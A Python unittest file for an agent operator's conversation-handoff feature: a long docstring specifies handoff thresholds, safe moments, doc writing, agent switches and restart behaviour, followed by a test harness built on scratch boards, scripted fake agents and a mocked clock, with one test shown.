"""A lane's conversation ends and the lane's next card starts a new one from a
handoff text (Lanes.start_fresh, the operator's own step), against a scratch
copy of the board (its lock on, a free pair of ports, a /tmp folder, never
8877) and a scripted agent that needs no model and no network
(fixtures/fake_acp_agent.py, each session/new giving a new id). The clock is
moved (acp.clock), never waited for.

  fresh     after start_fresh on an idle agent, its session is closed, its
            program's group ended and the record says off with the mark and
            no text; the next card opens session/new, and its first prompt is
            what the agent is, the line saying the text comes from the previous
            conversation, the text, then the card; the agent's name is new
  commit    while the new conversation's first turn runs, the record is the
            previous conversation's (session, name, past_sessions) and names the
            new one only in fresh, and the board counts both, each once; once
            the turn ends, the record moves to the new one, the old id goes to
            past_sessions and the mark is cleared
  running   nothing ends and nothing is marked while a turn, a tool call or a
            request for the person's OK is open, and the agent takes cards after
  off       an agent that went off gets the mark alone, and its next card starts
            the new conversation
  restart   an operator restart during the new conversation's first turn brings
            the new conversation back for its card, the record staying on the
            previous one until it answers (the mark keeps a copy of its own
            fields for that); one between
            the end and the next card starts the new conversation from the
            mark's file, or, with no file, clears the mark and picks the
            previous conversation up
  fails     a new conversation that cannot start has the previous one picked up
            for the card, with the mark kept; one that fails on its card counts
            the failure on the card, and the record stays on the previous one
  unset     a record whose fresh is not a mark picks its conversation up as before
  refused   an empty text, a file path that is not absolute and a lane with no
            record are turned down, with nothing changed

When a handoff is due, and the safe moment (the stand-in's usage reports set
with FAKE_ACP_USAGE):

  due       a conversation at or above the threshold (33 percent of the window
            its agent reports by default) is due, written once while it stays
            so; a report with no positive size makes nothing due; one already
            above the threshold when the operator starts is due at its next
            report, not before its card
  tuned     lowering the threshold makes a running conversation due at once and
            raising it clears the mark; one raised while the agent is off clears
            it before the agent's next card; any whole percent from 10 to 80 is
            followed, and a value outside that range is the default
  compact   a report under the threshold clears a due handoff, with a line in the
            log saying the agent compacted the conversation
  moment    the safe moment comes once nothing of the agent runs: the lane takes
            no card from it, the board keeps the cards and the reminders that
            wait or come meanwhile waiting, no second agent starts for the lane,
            and when no handoff goes ahead the old conversation takes them all;
            a card already waiting when a due turn ends does not hold the
            moment back, and goes to the new conversation after the handoff,
            one that waits past the board's typing hold too, since the listen
            calls of a turn holding its card's claim hand over no card (take=0)
            unless an answer to a request for the person's OK may come as one;
            whatever else runs (a background command, a process, owed steps, a
            result) leaves the calls handing cards over, so a due lane answers
            its cards while a background command runs; a turn running is
            never cut for it; a moment taken for workers past their time is
            not taken again until something ran, the listen calls waiting
            HANDOFF_LISTEN while workers wind down and as any once none runs;
            a reminder that goes off while
            the doc is written reaches the new conversation
  running   no safe moment while a turn, a turn held for a worker, a background
            command's tool call, a process a command started or a request for
            the person's OK is open; nor, with a scripted client, while a card
            is being handed over or claimed, a cut-off card waits, an answer or
            blocked steps are owed, or late work is being gathered
  blocked   a due handoff that finds no safe moment writes one line to the log
            naming each condition that blocks it (the open tool calls and the
            processes counted as work with their details, each non-empty list
            or flag, the listen check's own holds), looked at once a minute at
            most and said again only when what blocks changes (a process's
            start a second apart is no change) or ten minutes pass, with no
            key or address in it and a call's id and a worker's name in full
  alone     while a handoff cannot go ahead (HANDOFF_GOES_AHEAD off for this test),
            a due lane at its safe moment takes and answers its next card, no
            listen call is cut for it, no handoff turn is sent and no doc is
            written, though its agent has its handoffs folder and the skill
  setting   the threshold is a board setting only the board's pages and the
            signed-in phone save, and it reaches the operator in its poll's
            answer, this Mac's and a paired server's

The handoff turn and the doc (HANDOFF_GOES_AHEAD on, as shipped; the
stand-in answers the turn as FAKE_ACP_HANDOFF says; the skill's file, the
operator's folder and the internal folders are in the scratch folder, never
the person's):

  folder    each start, new or picked up again, gives the agent its lane's own
            handoffs folder in the operator's folder and no other (the
            stand-in logs the session's additionalDirectories), made 0700 with
            its handover.md (0600, the person's frontmatter, status perpetual);
            an agent that offers no added folders is given none, and no
            handoff starts for it
  written   at the safe moment, after the card that made it due was answered,
            one turn of the operator's own asks the agent to run the handoff
            skill and write exactly the file it names in the lane's handoffs
            folder, with the person's frontmatter linking [[handover]]; the
            file is kept as the skill wrote it, made 0600 and listed once in
            handover.md, the record says written with its path and no text, a
            step auto mode blocked in the turn is only counted in the log,
            nothing is posted on any card, and the project's internal folder
            beside it is left exactly as it was
  back      an empty doc, and a turn cut short, roll the handoff back: due again
            with the try counted, the file left where it is, nothing posted, and
            the conversation takes its next card
  tries     there is no limit to the tries: a handoff whose turns wrote no doc
            stays due and is tried again at each later safe moment (once per
            stretch of work, never in a loop of its own); every card that waited
            when a try rolled back is answered before the next try; a compaction
            clears it, and it is due anew when the conversation fills again; a record
            an earlier operator left (stage left) is due again with its tries
  asked     a request for the person's OK in the handoff turn is asked on the
            project's newest free Omni ticket (a new one when none is free) and
            the turn waits: the person's number is read off the board's state
            and passed on, the turn goes on, the doc is kept, and the old
            conversation answers the ticket once before it ends for the doc;
            words stop the turn (the table's words option too), which rolls back
            with the try counted, and reach the conversation as the card; with
            no answer the turn's time limit ends it, and a later answer goes
            over with the line saying the request had ended
  none      a project with no internal folder gets its handoff in its handoffs
            folder all the same
  failed    a program that ends in the handoff turn, and a turn that does not
            end once stopped, fail the agent as any failure does, with the try
            counted, and the lane's next card picks the same conversation up
  parts     with a scripted client: the handoffs folder, one per lane in the
            operator's folder, made 0700 with its handover.md, never through a
            link or for a name that is not a lane's; each kept doc listed once
            in handover.md, its updated date set, a link there never followed,
            and a doc outside the lane's folder listed nowhere; the
            doc's name and the next one when it is taken; the doc's checks; the
            plan limit's mark, for Claude Code alone, and its Fable window for
            a conversation on Fable alone; each reason a handoff does
            not start said once in the log, and on the project's next reply
            once (the plan's limit alone is silent); a project whose agent has
            no handoffs folder, or with no handoff instructions, listening as
            any does; a left handoff of an earlier operator read as due
  shipped   Facilitator's handoff instructions are a file of the operator's
            own (handoff-instructions.md), in the files a paired server is
            given; the turn's message names that file for Claude Code and
            Codex alike, never a skill, and no skill in a home folder is read;
            a conversation that skipped its handoff for the file's absence is
            still due, and hands off once the file is there
  nodoc     a switch that gets no handoff doc starts the other agent with its
            first reply ending in one plain line saying why, once

The new conversation from the doc (HANDOFF_GOES_AHEAD on, as above):

  ended     with the doc kept, at the same safe moment the old conversation is
            closed and its program's group ended, the record saying fresh due
            with the doc's path and none of its text; the lane's next card
            opens session/new with what the agent is, the line before the doc,
            the doc and the card; once that is answered the record moves over,
            the old id in past_sessions, the handoff and the mark cleared, and
            nothing of the handoff was posted on any card
  during    a card that comes during the handoff turn waits on the board and is
            answered once, after the turn: by the new conversation, after the
            doc, when the doc is kept, and by the old one when the turn rolls
            back
  decides   where the instructions, or anything the agent reads for them, say to
            ask the person, the turn has the agent decide and write its choice;
            without that line the stand-in asks, on an Omni ticket, and the turn
            waits
  late      a turn that overran its time and was stopped, answered only after
            the stop with a doc written, rolls back with the try counted, the
            file left and not kept, and the agent goes on taking cards
  ran       when something of the agent runs between the doc and the end, the
            conversation goes on taking cards and ends for the same doc, read
            again from its file, at its next safe moment, with no second
            handoff turn

A handoff that fails half way (the record at each stage; the stand-in's
FAKE_ACP_NEW_SESSION, FAKE_ACP_RESUME_TROUBLE and FAKE_ACP_CRASH):

  restarts  an operator that starts with a doc still to be written (due,
            winding with the stopped workers' notes, or writing left by an
            operator that was killed, which goes back to due with the try
            counted) brings the agent back with no card and asks for the doc at
            once, after the cards that waited for the lane, and the notes wake
            the new conversation; so does a rename of the project's folder; a
            card that picks up an off, due conversation is answered before the
            doc; a lane with nothing open, or a doc kept, is not brought back,
            and a moment that comes before the agent is kept among the running
            is looked for again at once; a doc kept before the
            operator ended (written) starts the new conversation at the next
            card, and is listed in handover.md then; at fresh due the next card
            starts it from the doc's file; a doc an earlier operator kept in
            the project's internal folder is read where it is, and nothing in
            that folder changes
  lost doc  a kept doc that is gone, or emptied, sends the handoff back to due
            with its tries, the mark cleared, and the old conversation answers
  gap       a restart while the new conversation's first turn waits on a worker
            or on a request for an OK brings that conversation back (never the
            old one): it is told the worker ended, or gets the person's answer
            with the line saying its request had ended, and the record moves
  fresh     a new conversation that cannot start counts a try, the old one is
            picked up for the card and ends again for the same doc at its next
            safe moment, with no limit, and the next card tries the new
            conversation again; when neither starts, the card gets the
            start-failure reply and nothing is deleted; one that fails on its
            first card counts a try and the mark stays
  limit     a handoff turn the plan's limit refuses rolls back, the agent going
            on, also when the refusal is Claude Code's own usage-limit error
            (guard: nothing but a switch reads that error, test_operator_acp.py),
            and no turn starts while the limit is at 98 percent or more; one
            under way when the plan reaches 99 percent is stopped, no try counted;
            the plan's weekly Fable window counts for a conversation on Fable
            alone: one on Opus starts and finishes its handoff with the window
            at 98 and at 99 percent, one on Fable starts none at 98 and is
            stopped at 99, no try counted
  setting   with a doc kept, a pick of the other agent starts it from the doc;
            a raised threshold or a compaction leaves a handoff past due to its
            steps (with a scripted client)
  end       the operator's own end in the handoff turn counts no try and
            posts nothing, and the handoff goes on once the operator is back
  two       two lanes due at once each write their own doc and start their own
            new conversation

The switch doc (the setting moves the project to the other agent; the Claude Code stand-in runs as "claude" and
the Codex stand-in as "codex", and the setting is picked as Settings saves it):

  switch    a running agent at its first quiet moment, or an off conversation picked up on its own agent before
            any card, writes the handoff doc in a turn of its own that names the agent the work moves to, and the
            other agent starts from the doc at the lane's next card, the old id in past_sessions: Claude Code to
            Codex and Codex to Claude Code; a card that waits meanwhile is answered once, by the other agent;
            workers running hold the doc back; the plan's 98 and 99 percent marks do not apply to it, though they
            still hold a threshold doc back; the threshold handoff's own text is unchanged
  undone    switching back before the quiet moment writes nothing, and after the doc was kept clears it
  plain     a conversation that never got its first card, one whose handoff cannot go ahead and one started from
            a doc that has not answered yet are switched as before, with no doc
  failed    an old agent that cannot write the doc for a reason other than its plan (no skill, no file, an error,
            a passing rate limit) is ended with the record's no_doc_for naming the setting, and the other agent
            starts at the next card with no doc, the old conversation not picked up again for that setting;
            when the setting goes back first, the old conversation picked up again drops no_doc_for, so a later
            switch to that setting writes the doc (with a scripted agent)
  restart  an operator that ends in the switch doc's turn puts the handoff back as it was, and so does the next
            operator when the record was left writing, which then writes the switch doc again

Reading a conversation back (the old agent's own program is started again and loads its saved conversation,
session/load, which calls no model; the stand-ins replay the prompts they recorded, a tool call and its output,
beside a usage report):

  readback  for each stand-in, Claude Code's and Codex's, a recorded conversation is written as plain text into one
            private file (0600, .txt) in the lane's handoffs folder: a first line naming the conversation, the
            agent, the session, the project and the time, then a section for each message, thought, tool call, tool
            call update and plan, oldest first, with no usage report and no other machine update; the program is
            started with session/load, its session closed and its program ended, no prompt is sent, nothing is
            posted and the lane's record is as it was, but for its pid fields, which are set while the program
            runs and cleared after; an earlier conversation file in the folder is removed first
  refused   an agent that offers no session/load, one that does not know the conversation, one whose load never
            answers, a program that cannot start and a file that cannot be written each fail with their own words,
            no file left, the program ended and the pid fields cleared; a request for an OK that comes to a helper
            is refused at once with its reject option, or by cancelling, and nothing is posted
  text      the file's sections as the plan lays them out: chunks of one message joined, tool calls with their input
            and content, updates headed by the call's title, content blocks of every kind, machine updates left
            out, its size and lines counted as written, and nothing of the replay held in memory

The separate agent (the old agent's switch doc turn ended in its own plan's usage-limit error, the one definite
sign that the plan has run out; the other agent's stand-in writes the doc as a one-off agent, started as any agent is, in
a session of its own, with the old conversation read back into a private file for it; each stand-in is the old agent in
one direction and the one-off in the other):

  elsewhere   Claude Code's plan ran out and a separate Codex writes the doc, and Codex's ran out and a separate
              Claude Code does: the old program ends, a second one loads the old conversation and ends, and the
              one-off opens a session of its own in the project's folder, given the handoffs folder; its message names
              the conversation file (which exists while it works, private), its size, the old conversation and
              what the old agent said; the doc is kept (private, listed in handover.md), the file is gone, the record
              says fresh due and the one-off's conversation is a past one at once; nothing is posted on any card, and
              the lane's next card starts the other agent from the doc; while the one-off works nothing of the lane
              is quiet and no card starts it
  no firing   no separate agent starts for a rate limit (Codex's), for the words near the usage-limit phrases (Claude
              Code's), or for a limits file that shows every window used up while the old agent can write its doc
  both out    when the other plan has run out too, the one waiting card gets the one reply (the approved words), the
              old conversation is kept as it was and no other agent starts; the same card is not tried again, and a
              newer message tries the whole switch again from the start, the old agent writing the doc if its plan has
              reset, else a separate agent
  one-off     a separate agent that writes no file, cannot be read back for, never ends (stopped at the time limit) or
              asks for an OK (refused at once with its reject option, logged, nothing posted) fails the doc for a reason
              that is not its plan: the other agent starts with no doc, the record names the setting and the file is
              gone; a doc the old agent left half written is named to it inside a sentence
  ends        an operator that ends while the separate agent works ends its program and leaves the record writing, off;
              the next start picks the old conversation up, puts the handoff back as it was and switches again; one
              that dies leaves its program to the next operator's end_leftovers by the lane's pid fields
  unit        with the two helpers scripted: what is kept, put back or left as it was for each outcome, the hold in
              want, nothing_running, start_fresh, stop and start, and the words of the message and the reply; with
              a real helper on a scripted client, one the operator ends before its program starts never starts it,
              and one it ends while the program starts ends that program at once, nothing sent to it either way

Before the doc is asked for (BeforeTheDoc, with the clock moved and a scripted client):

  background  a due handoff held only by the agent's own background command, monitor or process is told to the
              agent once it has been seen running a minute, with the ID that stops each, told again to stop now 10
              minutes later and every 10 minutes after, and asks for the doc once none runs; work that ends at once
              costs no message; workers running too are told first; the doc is never asked for while it runs
  workers     a worker that started after the others were told is told at once and the others are not told again;
              one that ignores "stop now" is told again every 10 minutes; late and new workers get their own
              messages one after the other; the log says which workers the doc waits for and when each was told; a
              record with no told counts its workers told when they were wound
  refused     a message to workers, or about background work, that the agent refused (a dropped network, a Mac that
              slept) told nothing: it is sent again once the network is back, not after the 10 minutes
  held        a doc held back by the plan's limit mark is looked for again by time with the usage file read anew, so
              it is asked for when the window resets or a lower usage is written, with no card; a doc turn a dropped
              network cut off is asked for again once the network is back; any other refusal waits for work as before
  quit        an agent brought back while its workers were being stopped is told of the handoff and each worker's
              note, not to carry the workers on (test_operator_workers.py runs it through a restart)

A handoff that never stalls (the new conversation always starts and nothing waits for the person's next message; the
tests set END_WAIT to 2 seconds and START no new conversation at the end of a handoff with no stopped worker unless they
say so, wake_with_no_notes, so the tests of the doc and the moment keep their subject):

  end       something of the old conversation that still runs a moment after the doc is kept is waited for with no
            listen call open, so a card that waits on the board goes to the new conversation and no second doc is
            written (the Dec 4 replay); one that still cannot end is looked at again within seconds by time; background
            work that holds the end is told to the agent in words for a kept doc
  retry     a refused, cut off, stopped or lost doc while stopped workers wait is looked for again by time after 2, 5,
            10, then 30 minutes; with none waiting, at the next stretch of work as before
  poll      carry_handoffs, the poll's own call, starts any handoff no conversation carries on: a kept doc after a held
            off wake, an idle end, an operator restart, a restart during the first message, a crash in the doc turn
            (the old conversation brought back to write the doc with no card); silently held at the plan's 98 percent
            and started once it is under; a refused start is tried again after 1, 2, 5, then 10 minutes, a card's start
            and the poll never make two starts, and the second failure in a row tells the person once, with the
            board's own pop-up; a lane the board's answer names no folder for is left alone
  no card   a new conversation no card started that cannot start is not replaced by the old one, a first message that
            ends without end_turn fails it, and with no stopped worker it still starts, with words for none
  notes     notes whose cards have no worker are named to the agent once after the first message, after a wake and after
            a card's start, for Claude Code and Codex; a switch and its undoing keep the notes

A newer operator and the handoff turn:

  waits     while the handoff turn runs, the turn of the card that made it due
            ended, the record says the agent is in the middle of a turn
            (lanes.mid_turn, which a newer operator reads before it replaces
            this one) and the operator is not quiet (Lanes.nothing_running, which
            the app's update waits for); once the turn ends it no longer does,
            whether the doc was kept or refused, the turn's time limit stopped
            it, its program ended or the operator ended

    python3 -B -m unittest tests/test_operator_handoff.py -v
"""

import calendar
import importlib.util
import json
import os
import re
import shutil
import stat
import sys
import tempfile
import threading
import time
import types
import unittest
import urllib.request
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
sys.path.insert(0, str(HERE.parent))
sys.path.insert(0, str(HERE.parent / "agent_operator"))

import acp  # noqa: E402
import agent_names  # noqa: E402
import board  # noqa: E402
import agent_operator  # noqa: E402
import lanes  # noqa: E402
from scratch_board import WindowBoard, until, untimed  # noqa: E402

FAKE = str(HERE / "fixtures" / "fake_acp_agent.py")
CODEX = str(HERE / "fixtures" / "fake_codex_agent.py")
HELPER = lanes._Helper      # the real one: Elsewhere scripts lanes._Helper
FIXED = calendar.timegm((2026, 11, 6, 22, 13, 51))      # the clock at the first conversation's start
LATER = FIXED + 3600                                    # and at the new conversation's
MINUTE = 60.0
HANDOFF = ("Handoff from the previous conversation.\n\nThe release checklist is half done; the person approved "
           "the new icon on Tuesday. Nothing is running.")
DOC = "---\nstatus: complete\n---\n\n# Handoff\n\nThe icon is approved; the release notes wait on the person.\n"
PREVIOUS_WORDS = "has ended, and this one continues its work"    # in the line that names the previous conversation
ASKED = "Follow Facilitator's handoff instructions"        # how the handoff turn's message asks for the doc (cards.HANDOFF_NOTE)
SERVER = {}
# an agent whose turns end while its workers go on, as the Claude agent's do (it takes background subagents): the
# listen calls of its due turns hand over no card (Orchestrator._turns_end_of_themselves)
TURNS_END = {"background_subagents": True}


def fake_intro(project, lane, told):
    """The first message the operator gives a scripted agent, from what its record says it was told (name, day and
    the line about the cheaper model): the worker its code name is shown with is on the cheaper model the line
    names, when it names one (the scripted Codex, on Astra: gpt-6.1-sol), else on the conversation's own model,
    which its code name starts with (haiku, claude-opus-5-5, gpt-6-astra)."""
    line = told.get("cheaper") or ""
    named = re.search(r'by passing the model "([^"]+)"', line)
    if named:
        model = next(m[0] for m in agent_names.MODELS if named.group(1) in (m[0], m[3]))
    else:
        model = "-".join(told["name"].split("-")[:-4])     # the name without its effort, date code and number
    return lanes.intro_text(project, lane, told["name"], told["day"], line or None, (model, "xhigh"))


def server():
    """The board's server.py, loaded once, its logs in a /tmp folder."""
    if "module" not in SERVER:
        logs = tempfile.mkdtemp(prefix="operator-handoff-logs-", dir="/tmp")
        SERVER["logs"] = logs
        before = os.environ.get("FACILITATOR_LOG_DIR")
        os.environ["FACILITATOR_LOG_DIR"] = logs
        try:
            spec = importlib.util.spec_from_file_location("facilitator_server_handoff", HERE.parent / "server.py")
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
        finally:
            if before is None:
                os.environ.pop("FACILITATOR_LOG_DIR", None)
            else:
                os.environ["FACILITATOR_LOG_DIR"] = before
        SERVER["module"] = module
    return SERVER["module"]


class Handoff(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.root = Path(tempfile.mkdtemp(prefix="operator-handoff-", dir="/tmp")).resolve()
        os.environ["FACILITATOR_TEST_LOCK"] = "1"
        cls.board = WindowBoard(cls.root)
        assert cls.board.port != 8877
        try:
            cls.board.start()
            cls.allowed = cls.board.home / "allowed"
            cls.allowed.mkdir()
            # a stand-in for Facilitator's handoff instructions, which the turn names; the stand-in agent never
            # reads it (the real file is the operator's own, in its folder: one test below reads that one)
            cls.skill = cls.root / "operator-files" / "handoff-instructions.md"
            cls.skill.parent.mkdir(parents=True)
            cls.skill.write_text("A stand-in for Facilitator's handoff instructions.\n")
            cls.folder = cls.board.data / "operator"
            cls.folder.mkdir(mode=0o700)
            (cls.folder / "mac.json").write_text(json.dumps({"board": cls.board.base, "key": str(cls.board.key_file)}))
            assert agent_operator.make_secret(cls.folder / "operator.key")
        except BaseException:
            cls.tearDownClass()
            raise

    @classmethod
    def tearDownClass(cls):
        cls.board.stop()
        os.environ.pop("FACILITATOR_TEST_LOCK", None)
        shutil.rmtree(cls.root, ignore_errors=True)
        if SERVER.get("logs"):
            shutil.rmtree(SERVER["logs"], ignore_errors=True)

    # -- helpers
    def setUp(self):
        record = self.folder / "agents.json"
        if record.exists():
            record.unlink()
        Handoff.count = getattr(Handoff, "count", 0) + 1
        self.prompts = self.root / ("prompts-%d.log" % Handoff.count)
        self.log = self.root / ("fake-%d.log" % Handoff.count)
        self.sessions = self.root / ("sessions-%d.json" % Handoff.count)
        self.codex_sessions = self.root / ("codex-sessions-%d.json" % Handoff.count)
        self.cwds = self.root / ("cwds-%d.log" % Handoff.count)
        self.usage = self.root / ("usage-%d.json" % Handoff.count)
        self.env = {"FAKE_ACP_PROMPTS": str(self.prompts), "FAKE_ACP_LOG": str(self.log), "FAKE_ACP_CLOSE": "1",
                    "FAKE_ACP_WAY": "resume", "FAKE_ACP_SESSIONS": str(self.sessions),
                    "FAKE_ACP_USAGE": str(self.usage), "FAKE_ACP_CWD_LOG": str(self.cwds)}
        self.shift = 0.0
        real = time.monotonic
        # the date code in an agent's name reads the local day: the tests fix the clock at moments of one day, and a
        # card handed over on the real clock is on another, so the day is the same whatever clock is asked
        patches = [mock.patch.object(acp, "clock", lambda: real() + self.shift),
                   mock.patch.object(lanes, "local_time", lambda at: time.gmtime(FIXED)),
                   mock.patch.object(lanes, "QUIET_EVERY", 0.2),
                   # the wait for the old conversation's next quiet second is seconds here, not 30, so a test that keeps
                   # something running at the end sees the step looked at again soon
                   mock.patch.object(lanes, "END_WAIT", 2),
                   mock.patch.object(lanes, "END_AGAIN", 1)]
        # a new conversation starts right after its handoff whether or not workers were stopped (Lanes._wake_lane),
        # and most tests here are about the doc, the moment and the retries, which start nothing: they leave that
        # start off unless a test sets wake_with_no_notes (the tests of the start with no stopped worker)
        self.wake_with_no_notes = False
        real_wake = lanes.Lanes._wake_lane

        def wake_lane(one, mine, notes):
            if lanes._note_list(notes) or self.wake_with_no_notes:
                return real_wake(one, mine, notes)

        patches.append(mock.patch.object(lanes.Lanes, "_wake_lane", wake_lane))
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)

    def generation(self, entry=None, sent=True, **env):
        """A Lanes on the shared record: the operator of one run of the program. The board's threshold has come
        (the default, none saved) unless sent is False: an operator that started before the board's poll answer."""
        table = {"fake": {"label": "The fake agent", "program": sys.executable, "args": [FAKE],
                          "env": {**self.env, **env}, **(entry or {})}}
        notes = []
        mine = lanes.Lanes(self.folder, self.board.base, self.board.key_file, table=table, home=str(self.allowed),
                           note=notes.append, session_meta={"marker": "meta"})
        mine.notes = notes
        if sent:
            mine.handoff_percent = agent_names.HANDOFF_DEFAULT
        # the stand-in skill, never the one in the home folder of whoever runs the tests
        mine.handoff_instructions = str(self.skill)
        self.addCleanup(mine.close_all)
        return mine

    def lane(self, name):
        folder = self.allowed / name
        folder.mkdir(exist_ok=True)
        status, made = self.board.call("POST", "/project?name=" + name, str(folder), page=True)
        self.assertEqual(status, 200, made)
        return made["id"], folder

    def say(self, lane, title, words):
        card = self.board.new_card(lane, title)
        self.board.say(card, words)
        return card

    def reply_of(self, card, seconds=40):
        return until(lambda: self.board.card(card).get("reply"), seconds)

    def entry(self, lane):
        record = json.loads((self.folder / "agents.json").read_text())["agents"]
        return next((e for e in record if e["lane"] == lane), None)

    def logged(self, key):
        if not self.log.exists():
            return []
        return [json.loads(line)[key] for line in self.log.read_text().splitlines() if key in json.loads(line)]

    def picked_up(self):
        return [(p["how"], p["sessionId"]) for p in self.logged("picked_up")]

    def prompts_sent(self):
        """Each prompt word for word as the agent was handed it, what the board says about time on the card
        included, as a conversation read back holds it."""
        if not self.prompts.exists():
            return []
        return [json.loads(line)["prompt"] for line in self.prompts.read_text().splitlines()]

    def prompts_seen(self):
        return [untimed(prompt) for prompt in self.prompts_sent()]

    def started(self, name, entry=None, wait=None, **env):
        """A running agent that has answered one card and is idle. wait, when
        given, is how long each of its listen calls waits."""
        lane, folder = self.lane(name)
        mine = self.generation(entry, **env)
        if wait is not None:
            mine.wait_seconds = wait
        with mock.patch.object(lanes, "now", lambda: FIXED):
            mine.start(lane, "fake", "", "haiku", str(folder), name)
        card = self.say(lane, "First", "words of the first card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the first card")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        return mine, lane, folder

    def next_card(self, mine, lane, folder, words, title="Second"):
        """A card on the lane, which the board wants started: the lane's next start."""
        card = self.say(lane, title, words)
        self.wants(mine, lane, folder)
        return card

    def wants(self, mine, lane, folder):
        """The board's answer to a poll wants the lane started: the lane's next start."""
        wanted = [{"lane": lane, "folder": str(folder), "project": folder.name, "since": time.time(),
                   "trusted": True}]
        with mock.patch.object(lanes, "now", lambda: LATER):
            for thread in mine.want(wanted):
                thread.join(60)

    def told_of(self, lane):
        """What the lane's newest conversation was told last, {name, day}: its own copy in the mark while it has
        not answered after a start from a handoff, else the record's."""
        entry = self.entry(lane) or {}
        kept = (entry.get("fresh") or {}).get("entry") or {}
        return kept.get("told") or entry.get("told")

    def first_prompt(self, lane, folder, card, title="Second", text=HANDOFF, previous="haiku-default-irm-06-1"):
        """The first prompt of a conversation started from text, up to the card's words: what it is (named as the
        record says it was told, with the date code of the day it was handed the card), the line naming the
        conversation it continues (previous), the text, and the line saying the project has no lessons file yet
        (these tests write none), which is given after the text and before the card."""
        told = self.told_of(lane)
        none = lanes.cards.lessons_standing(str(self.handoffs_of(lane) / lanes.LESSONS), None, 0)
        return (fake_intro(folder.name, lane, told) + "\n\n" + lanes.previous_line(previous)
                + "\n\n" + text.strip() + "\n\n" + none + "\n\nCard %s: %s\n\n" % (card, title))

    def doc_of(self, handoffs, lane, name="haiku-default-irm-06-1", at=LATER):
        """The handoff doc's path the operator names at the epoch seconds at,
        for the conversation named name (started() starts haiku, on Nov 6)."""
        stamp = time.localtime(at)
        return handoffs / ("handoff-%s-%s-%s-auto-%s.md" % (time.strftime("%Y%m%d", stamp), lane, name,
                                                           time.strftime("%H%M", stamp)))

    def ended_for_doc(self, lane):
        """A card makes the conversation due; at its safe moment it writes its
        doc and ends for it, the record saying fresh due. The card's id."""
        with mock.patch.object(lanes, "now", lambda: LATER):
            card = self.due_now(lane)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), self.entry(lane))
        return card

    def move(self, minutes):
        self.shift += minutes * MINUTE

    def stays(self, mine, lane, seconds=1.0):
        time.sleep(seconds)
        self.assertEqual(mine.running(), [lane], mine.notes)
        self.assertEqual(self.entry(lane)["state"], "running")

    def use(self, used, size=200000):
        """The stand-in's usage reports from now on: used of size tokens."""
        self.usage.write_text(json.dumps({"used": used, "size": size}))

    def stage(self, lane):
        return ((self.entry(lane) or {}).get("handoff") or {}).get("stage")

    def said(self, mine, words):
        """How many lines of the operator's log hold words."""
        return len([n for n in list(mine.notes) if words in n])

    def unread(self, lane):
        status, said = self.board.call("GET", "/unread?project=" + lane)
        self.assertEqual(status, 200, said)
        return said["queued"]

    def hook(self, mine, hold=None):
        """What comes after the safe moment, recorded: for each call, whether
        the agent took no card then, the turns open and the prompts sent so
        far. It waits for hold (an Event) when given, then answers that no
        handoff went ahead, as the operator's own step does."""
        calls = []

        def hand_off(one):
            calls.append({"off_now": one._off_now, "open": one.client.turns_open(), "prompts": len(self.prompts_seen())})
            if hold is not None:
                hold.wait(90)
            return False

        mine.hand_off = hand_off
        return calls

    def handoffs_of(self, lane):
        """The lane's own handoffs folder, in the operator's folder."""
        return (self.folder / "handoffs" / lane).resolve()

    def attachments_of(self, lane):
        """The lane's own attachments folder, in the operator's folder."""
        return (self.folder / "attachments" / lane).resolve()

    def internal(self, folder):
        """The project's internal folder, made beside its folder, as this
        project's own is, holding a note of the person's: (the folder, what is
        in it now), to show nothing in it is touched."""
        place = folder.parent / (folder.name + "-internal")
        place.mkdir(exist_ok=True)
        (place / "notes-of-the-person.md").write_text("---\nstatus: complete\n---\n\nThe person's own note.\n")
        return place, self.snapshot(place)

    @staticmethod
    def snapshot(place):
        """Each file and folder in place, with its mode, size, time and bytes."""
        seen = {}
        for path in sorted(Path(place).rglob("*")):
            st = os.lstat(path)
            seen[str(path)] = (st.st_mode, st.st_size, st.st_mtime_ns,
                               path.read_bytes() if stat.S_ISREG(st.st_mode) else None)
        return seen

    def moc(self, lane):
        """The lines of handover.md in the lane's handoffs folder that list a doc."""
        text = (self.handoffs_of(lane) / "handover.md").read_text()
        return [line for line in text.splitlines() if line.startswith("- [[")]

    def writes(self, name, how="write", entry=None, **env):
        """A running agent whose handoff can go ahead, answering its handoff
        turn as how says (FAKE_ACP_HANDOFF), with the handoff skill in place:
        and the lane's handoffs folder, where its doc goes. entry adds fields
        to its table entry."""
        self.goes_ahead()
        self.use(1000)
        mine, lane, folder = self.started(name, entry, wait=2, FAKE_ACP_HANDOFF=how, FAKE_ACP_HANDOFF_TEXT=DOC, **env)
        mine.handoff_instructions = str(self.skill)
        return mine, lane, folder, self.handoffs_of(lane)

    def due_now(self, lane, words="words that make it due"):
        """A card whose turn's usage report makes the conversation due, answered."""
        self.use(150000)        # 75 percent of 200000
        card = self.say(lane, "Due", words)
        self.assertEqual(self.reply_of(card), "ECHO: " + words)
        return card

    def posts(self):
        """Each card on the board and how many replies it has had."""
        return {b["id"]: b.get("replies", 0) for b in self.board.state()["boxes"]}

    def handoff_prompts(self):
        return [p for p in self.prompts_seen() if ASKED in p]

    def tries(self, lane):
        return ((self.entry(lane) or {}).get("handoff") or {}).get("tries")

    # -- fresh
    def test_a_card_that_joins_the_first_message_after_a_handoff_is_told_its_last_message_goes_on_it(self):
        mine, lane, folder, handoffs = self.writes("wake-joined", entry={"background_subagents": True},
                                                   FAKE_ACP_BUNDLE="1", FAKE_ACP_BUNDLE_WINDOW="5")
        real, seen = mine._bring_up, {}

        def bring_up(*args):
            seen["card"] = self.say(lane, "Can the magic box reach a model?", "words during the wake")
            return real(*args)

        mine._bring_up = bring_up
        self.keep_doc(mine, lane, handoffs)
        self.ended(mine, lane)
        self.assertTrue(until(lambda: "card" in seen, 20), mine.notes)
        self.assertTrue(until(lambda: self.logged("bundle") == [2], 30), (self.logged("bundle"), mine.notes[-5:]))
        sent = self.prompts_sent()
        woke = next(p for p in sent if "not from a card" in p)
        joined = next(p for p in sent if "words during the wake" in p)
        self.assertIn("Nothing you write in this turn is posted on any card", woke)
